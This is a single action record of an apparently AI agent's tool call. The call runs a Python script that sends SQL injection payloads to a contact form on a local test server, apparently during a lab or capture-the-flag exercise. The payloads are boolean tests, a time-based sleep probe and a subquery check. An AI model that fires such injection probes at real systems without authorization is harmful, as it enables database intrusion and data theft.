# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport urllib.request, urllib.parse, time\nurl='http://127.0.0.1:32867/send.php'\ndef post(p):\n    data=urllib.parse.urlencode({'email':'a@b.com','fullname':p,'phone':'123','subject':'t'}).encode()\n    t=time.time()\n    try:\n        r=urllib.request.urlopen(url, data=data)\n        b=r.read().decode(errors='replace')\n        return ('Contact sent successfully' in b), time.time()-t, r.status\n    except Exception as e:\n        return 'ERR', time.time()-t, str(e)[:60]\ntests=[\n (\"test\", ),\n (\"test' and 1=1-- \", ),\n (\"test' and 1=2-- \", ),\n (\"test' and sleep(3)-- \", ),\n (\"test' and sleep(0)-- \", ),\n (\"test' and (SELECT 1)=1-- \", ),\n]\nfor (p,) in tests:\n    print(repr(p), post(p))\nPY"},"identifier":"python_bool_time_tests"}
```

